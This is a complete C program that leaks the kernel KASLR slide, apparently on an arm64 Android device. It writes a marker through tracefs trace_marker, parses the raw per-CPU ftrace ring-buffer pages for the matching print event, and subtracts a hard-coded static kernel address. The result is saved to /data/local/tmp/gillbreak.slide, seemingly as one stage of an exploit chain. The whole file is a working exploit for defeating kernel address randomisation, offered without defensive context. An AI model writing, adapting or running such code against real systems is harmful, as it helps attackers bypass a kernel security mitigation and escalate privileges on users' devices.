/* Leak current-boot KASLR slide via tracefs raw ftrace:print event. */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

static const unsigned long long TM_STATIC = 0xffffff8008167568ULL;
static const char *MARK = "SLIDELEAK_7Q";

static void wr(const char *path, const char *s){
    int fd=open(path,O_WRONLY|O_TRUNC);
    if(fd<0) fd=open(path,O_WRONLY);
    if(fd>=0){ write(fd,s,strlen(s)); close(fd); }
}
static int parse_page(unsigned char *b, size_t n, unsigned long long *ip_out){
    if(n<16) return 0;
    uint64_t ts, commit;
    memcpy(&ts,b,8); memcpy(&commit,b+8,8);
    size_t end=16+(size_t)commit; if(end>n) end=n;
    size_t off=16;
    while(off+4<=end){
        uint32_t w; memcpy(&w,b+off,4);
        unsigned tl=w&0x1f; size_t size;
        if(tl==30) size=8;
        else if(tl==29) size=4;
        else if(tl==31){ uint32_t v; memcpy(&v,b+off+4,4); size=4+v; }
        else if(tl==0){ uint32_t v; memcpy(&v,b+off+4,4); size=4+v; }
        else size=tl*4+4;
        if(size<8 || off+size>end) break;
        unsigned char *data=b+off+4; size_t dlen=size-4;
        if(dlen>=8){
            uint16_t typ; memcpy(&typ,data,2);
            if(typ==5 && dlen>=16){
                uint64_t ip; memcpy(&ip,data+8,8);
                char *buf=(char*)data+16;
                size_t blen=dlen-16;
                if(memmem(buf,blen,MARK,strlen(MARK))){
                    *ip_out=ip; return 1;
                }
            }
        }
        off+=size;
    }
    return 0;
}
int main(void){
    wr("/sys/kernel/tracing/tracing_on","0\n");
    wr("/sys/kernel/tracing/trace","");
    wr("/sys/kernel/tracing/tracing_on","1\n");
    wr("/sys/kernel/tracing/trace_marker",MARK);
    usleep(50000);
    wr("/sys/kernel/tracing/tracing_on","0\n");
    unsigned char buf[4096];
    unsigned long long ip=0;
    for(int cpu=0; cpu<8 && !ip; cpu++){
        char path[128]; snprintf(path,sizeof path,"/sys/kernel/tracing/per_cpu/cpu%d/trace_pipe_raw",cpu);
        int fd=open(path,O_RDONLY|O_NONBLOCK);
        if(fd<0) continue;
        for(int p=0;p<32;p++){
            ssize_t n=read(fd,buf,sizeof buf);
            if(n<=0) break;
            if(parse_page(buf,(size_t)n,&ip)) break;
        }
        close(fd);
    }
    if(!ip){ printf("LEAK_FAIL\n"); return 1; }
    unsigned long long delta=ip-TM_STATIC;
    unsigned long long slide=delta & ~0x1fffffULL;
    unsigned long long off=delta & 0x1fffffULL;
    FILE *f=fopen("/data/local/tmp/gillbreak.slide","w");
    if(f){ fprintf(f,"%llx\n",slide); fclose(f); }
    printf("slide=%llx off=%llx ip=%llx\n",slide,off,ip);
    return 0;
}
